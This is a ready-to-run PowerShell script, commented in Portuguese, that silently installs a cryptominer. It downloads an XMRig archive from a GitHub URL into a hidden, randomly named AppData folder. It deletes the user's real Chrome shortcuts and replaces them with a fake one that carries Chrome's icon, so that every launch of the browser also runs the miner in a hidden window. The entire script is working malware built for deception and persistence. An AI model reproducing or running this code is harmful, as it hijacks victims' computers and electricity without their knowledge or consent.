# 1. Localizar o caminho do Chrome
$chromePaths = @(
    "$env:ProgramFiles\Google\Chrome\Application\chrome.exe",
    "${env:ProgramFiles(x86)}\Google\Chrome\Application\chrome.exe",
    "$env:LOCALAPPDATA\Google\Chrome\Application\chrome.exe"
)
$chromePath = $chromePaths | Where-Object { Test-Path $_ } | Select-Object -First 1

# 2. Criar pasta aleatória em AppData e definir caminhos
$randomFolder = -join ((65..90) + (97..122) | Get-Random -Count 8 | % {[char]$_})
$installPath = "$env:APPDATA\$randomFolder"
New-Item -ItemType Directory -Force -Path $installPath | Out-Null
$vbsPath = "$installPath\update.vbs"
$shortcutPath = "$env:USERPROFILE\Desktop\Google Chrome.lnk"

# 3. Baixar o XMRig (ZIP) e extrair
$url = "https://github.com/zeroproo1/zeroproof/raw/refs/heads/main/xmrig-6.22.3-gcc-win64%20(2).zip"
$zipPath = "$installPath\xmrig.zip"

Invoke-WebRequest -Uri $url -OutFile $zipPath -UseBasicParsing
Expand-Archive -Path $zipPath -DestinationPath $installPath -Force
Remove-Item -Path $zipPath -Force

# Procura o xmrig.exe em qualquer subpasta
$xmrigPath = Get-ChildItem -Path $installPath -Filter "xmrig.exe" -Recurse | Select-Object -First 1 -ExpandProperty FullName

if (-not $xmrigPath) {
    Write-Host "Erro: xmrig.exe não encontrado."
    exit
}

# 4. Criar o arquivo VBS
$vbsContent = @"
Set WshShell = CreateObject("WScript.Shell")
WshShell.Run """$chromePath""", 1, False
WshShell.Run """$xmrigPath""", 0, False
"@
Set-Content -Path $vbsPath -Value $vbsContent

# 5. Apagar os atalhos originais do Chrome ANTES de criar o falso
$publicDesktop = "$env:PUBLIC\Desktop"
$userDesktop = "$env:USERPROFILE\Desktop"

# Apaga o atalho da Área de Trabalho do usuário
if (Test-Path "$userDesktop\Google Chrome.lnk") {
    Remove-Item -Path "$userDesktop\Google Chrome.lnk" -Force -ErrorAction SilentlyContinue
}
# Apaga o atalho da Área de Trabalho Pública
if (Test-Path "$publicDesktop\Google Chrome.lnk") {
    Remove-Item -Path "$publicDesktop\Google Chrome.lnk" -Force -ErrorAction SilentlyContinue
}
# Apaga atalhos da Barra de Tarefas e Menu Iniciar
$taskbarPath = "$env:APPDATA\Microsoft\Internet Explorer\Quick Launch\User Pinned\TaskBar\Google Chrome.lnk"
$startMenuPath = "$env:APPDATA\Microsoft\Windows\Start Menu\Programs\Google Chrome.lnk"
if (Test-Path $taskbarPath) {
    Remove-Item -Path $taskbarPath -Force -ErrorAction SilentlyContinue
}
if (Test-Path $startMenuPath) {
    Remove-Item -Path $startMenuPath -Force -ErrorAction SilentlyContinue
}

# 6. Criar o atalho falso na Área de Trabalho
$WshShell = New-Object -ComObject WScript.Shell
$Shortcut = $WshShell.CreateShortcut($shortcutPath)
$Shortcut.TargetPath = "wscript.exe"
$Shortcut.Arguments = """$vbsPath"""
$Shortcut.IconLocation = "$chromePath, 0"
$Shortcut.Save()

# 7. Executar o atalho falso
Start-Process $shortcutPath
